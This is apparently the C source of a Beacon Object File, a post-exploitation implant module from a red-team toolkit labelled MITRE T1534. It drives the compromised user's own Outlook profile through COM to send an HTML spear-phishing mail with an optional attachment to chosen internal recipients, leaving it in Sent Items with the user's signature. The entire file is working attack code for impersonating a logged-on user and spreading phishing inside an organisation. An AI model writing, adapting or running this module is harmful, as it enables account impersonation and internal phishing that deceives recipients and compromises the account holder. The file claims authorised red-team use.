/* outlook-send.c — internal spear-phish via the Outlook COM object model.
 *
 * Sends ONE mail item as the logged-on user through their own Outlook profile
 * (Primitiv 2 of the internal spear-phishing blueprint; MITRE T1534). See
 * bofdefs.h for the why/scope and README.md for detonation notes.
 *
 * Beacon args (packed by pkg/bof.PackArgs in this exact order — see
 * pkg/bof/outlookbof.BuildPayload):
 *     to       (string)  one or more recipients, ';'-separated (SMTP or display)
 *     subject  (string)
 *     body     (string)  HTML (set as HTMLBody so the user's signature is kept)
 *     attach   (string)  optional local path on the target; "" = no attachment
 *
 * AUTHORIZED RED-TEAM USE ONLY.
 */
#include "bofdefs.h"

/* IID_NULL / IID_IDispatch / CLSID lookup uses ProgID, so we only need NULL. */
static const IID IID_NULL = {0, 0, 0, {0, 0, 0, 0, 0, 0, 0, 0}};

/* ---- small helpers -------------------------------------------------------- */

/* HeapAlloc a UTF-16 copy of a UTF-8/ANSI C string. Caller HeapFrees it. */
static WCHAR *to_wide(const char *s) {
    if (!s) s = "";
    int need = KERNEL32$MultiByteToWideChar(CP_UTF8, 0, s, -1, 0, 0);
    if (need <= 0) return 0;
    WCHAR *w = (WCHAR *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 0, (u64)need * sizeof(WCHAR));
    if (!w) return 0;
    KERNEL32$MultiByteToWideChar(CP_UTF8, 0, s, -1, w, need);
    return w;
}

static void heap_free(void *p) {
    if (p) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, p);
}

/* Wrap a C string as a BSTR (via a transient wide buffer). NULL on failure. */
static BSTR to_bstr(const char *s) {
    WCHAR *w = to_wide(s);
    if (!w) return 0;
    BSTR b = OLEAUT32$SysAllocString(w);
    heap_free(w);
    return b;
}

/* Resolve one method/property name to its DISPID on the given dispatch object. */
static HRESULT disp_id(IDispatch *p, const WCHAR *name, DISPID *out) {
    LPOLESTR n = (LPOLESTR)name;
    return p->lpVtbl->GetIDsOfNames(p, &IID_NULL, &n, 1, LOCALE_USER_DEFAULT, out);
}

/* Put a BSTR property by name: obj.<name> = value. */
static HRESULT put_bstr(IDispatch *p, const WCHAR *name, BSTR value) {
    DISPID id;
    HRESULT hr = disp_id(p, name, &id);
    if (hr != S_OK) return hr;

    VARIANT arg;
    OLEAUT32$VariantInit(&arg);
    arg.vt = VT_BSTR;
    arg.u.bstrVal = value;

    DISPID putId = DISPID_PROPERTYPUT;
    DISPPARAMS dp;
    dp.rgvarg = &arg;
    dp.cArgs = 1;
    dp.rgdispidNamedArgs = &putId;
    dp.cNamedArgs = 1;

    return p->lpVtbl->Invoke(p, id, &IID_NULL, LOCALE_USER_DEFAULT,
                             DISPATCH_PROPERTYPUT, &dp, 0, 0, 0);
}

/* Get a dispatch-typed property by name: out = obj.<name>. */
static HRESULT get_dispatch(IDispatch *p, const WCHAR *name, IDispatch **out) {
    DISPID id;
    HRESULT hr = disp_id(p, name, &id);
    if (hr != S_OK) return hr;

    DISPPARAMS dp = {0, 0, 0, 0};
    VARIANT res;
    OLEAUT32$VariantInit(&res);
    hr = p->lpVtbl->Invoke(p, id, &IID_NULL, LOCALE_USER_DEFAULT,
                           DISPATCH_PROPERTYGET, &dp, &res, 0, 0);
    if (hr != S_OK) return hr;
    if (res.vt != VT_DISPATCH || !res.u.pdispVal) return -1;
    *out = (IDispatch *)res.u.pdispVal;
    return S_OK;
}

/* Call a no-argument method by name (e.g. Send). */
static HRESULT call_method0(IDispatch *p, const WCHAR *name) {
    DISPID id;
    HRESULT hr = disp_id(p, name, &id);
    if (hr != S_OK) return hr;
    DISPPARAMS dp = {0, 0, 0, 0};
    return p->lpVtbl->Invoke(p, id, &IID_NULL, LOCALE_USER_DEFAULT,
                             DISPATCH_METHOD, &dp, 0, 0, 0);
}

/* Call a method with a single VARIANT arg; optional dispatch result. */
static HRESULT call_method1(IDispatch *p, const WCHAR *name, VARIANT *arg, IDispatch **out) {
    DISPID id;
    HRESULT hr = disp_id(p, name, &id);
    if (hr != S_OK) return hr;
    DISPPARAMS dp;
    dp.rgvarg = arg;
    dp.cArgs = 1;
    dp.rgdispidNamedArgs = 0;
    dp.cNamedArgs = 0;
    VARIANT res;
    OLEAUT32$VariantInit(&res);
    hr = p->lpVtbl->Invoke(p, id, &IID_NULL, LOCALE_USER_DEFAULT,
                           DISPATCH_METHOD, &dp, out ? &res : 0, 0, 0);
    if (hr != S_OK) return hr;
    if (out) {
        if (res.vt != VT_DISPATCH || !res.u.pdispVal) return -1;
        *out = (IDispatch *)res.u.pdispVal;
    }
    return S_OK;
}

/* ---- entry ---------------------------------------------------------------- */

void go(char *argsBuf, int argsLen) {
    datap parser;
    BeaconDataParse(&parser, argsBuf, argsLen);
    char *to      = BeaconDataExtract(&parser, 0);
    char *subject = BeaconDataExtract(&parser, 0);
    char *body    = BeaconDataExtract(&parser, 0);
    char *attach  = BeaconDataExtract(&parser, 0);

    if (!to || !to[0]) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: no recipient (--to required)");
        return;
    }

    HRESULT hr = OLE32$CoInitializeEx(0, COINIT_APARTMENTTHREADED);
    /* S_OK or S_FALSE(1, already initialised) are both fine; only balance
     * CoUninitialize when we actually initialised. */
    int didInit = (hr == S_OK);

    CLSID clsid;
    WCHAR *progId = to_wide("Outlook.Application");
    hr = OLE32$CLSIDFromProgID(progId, &clsid);
    heap_free(progId);
    if (hr != S_OK) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: CLSIDFromProgID failed (0x%lx) — Outlook not installed?", (unsigned long)hr);
        if (didInit) OLE32$CoUninitialize();
        return;
    }

    static const IID IID_IDispatch = {0x00020400, 0x0000, 0x0000, {0xC0,0,0,0,0,0,0,0x46}};
    IDispatch *pApp = 0;
    hr = OLE32$CoCreateInstance(&clsid, 0, CLSCTX_ALL, &IID_IDispatch, (void **)&pApp);
    if (hr != S_OK || !pApp) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: CoCreateInstance failed (0x%lx) — no interactive Outlook session?", (unsigned long)hr);
        if (didInit) OLE32$CoUninitialize();
        return;
    }

    /* pMail = pApp.CreateItem(0)  (0 = olMailItem) */
    IDispatch *pMail = 0;
    {
        VARIANT arg;
        OLEAUT32$VariantInit(&arg);
        arg.vt = VT_I4;
        arg.u.lVal = 0;
        hr = call_method1(pApp, L"CreateItem", &arg, &pMail);
    }
    if (hr != S_OK || !pMail) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: CreateItem failed (0x%lx)", (unsigned long)hr);
        pApp->lpVtbl->Release(pApp);
        if (didInit) OLE32$CoUninitialize();
        return;
    }

    /* Set To / Subject / HTMLBody. */
    BSTR bTo   = to_bstr(to);
    BSTR bSubj = to_bstr(subject ? subject : "");
    BSTR bBody = to_bstr(body ? body : "");
    HRESULT hrTo   = put_bstr(pMail, L"To", bTo);
    HRESULT hrSubj = put_bstr(pMail, L"Subject", bSubj);
    HRESULT hrBody = put_bstr(pMail, L"HTMLBody", bBody);
    if (bTo) OLEAUT32$SysFreeString(bTo);
    if (bSubj) OLEAUT32$SysFreeString(bSubj);
    if (bBody) OLEAUT32$SysFreeString(bBody);
    if (hrTo != S_OK || hrSubj != S_OK || hrBody != S_OK) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: set fields failed (To=0x%lx Subj=0x%lx Body=0x%lx)",
                     (unsigned long)hrTo, (unsigned long)hrSubj, (unsigned long)hrBody);
        pMail->lpVtbl->Release(pMail);
        pApp->lpVtbl->Release(pApp);
        if (didInit) OLE32$CoUninitialize();
        return;
    }

    /* Optional: pMail.Attachments.Add(path). */
    if (attach && attach[0]) {
        IDispatch *pAtts = 0;
        HRESULT hrA = get_dispatch(pMail, L"Attachments", &pAtts);
        if (hrA == S_OK && pAtts) {
            VARIANT arg;
            OLEAUT32$VariantInit(&arg);
            arg.vt = VT_BSTR;
            arg.u.bstrVal = to_bstr(attach);
            HRESULT hrAdd = call_method1(pAtts, L"Add", &arg, 0);
            if (arg.u.bstrVal) OLEAUT32$SysFreeString(arg.u.bstrVal);
            pAtts->lpVtbl->Release(pAtts);
            if (hrAdd != S_OK) {
                BeaconPrintf(CALLBACK_ERROR, "outlook-send: Attachments.Add failed (0x%lx) — check the path on target", (unsigned long)hrAdd);
                pMail->lpVtbl->Release(pMail);
                pApp->lpVtbl->Release(pApp);
                if (didInit) OLE32$CoUninitialize();
                return;
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "outlook-send: could not get Attachments (0x%lx)", (unsigned long)hrA);
        }
    }

    /* Send. */
    hr = call_method0(pMail, L"Send");
    if (hr != S_OK) {
        BeaconPrintf(CALLBACK_ERROR, "outlook-send: Send failed (0x%lx) — programmatic-access guard or no MAPI session?", (unsigned long)hr);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "outlook-send: mail sent as the logged-on user (in Sent Items, signature applied) -> %s", to);
    }

    pMail->lpVtbl->Release(pMail);
    pApp->lpVtbl->Release(pApp);
    if (didInit) OLE32$CoUninitialize();
}
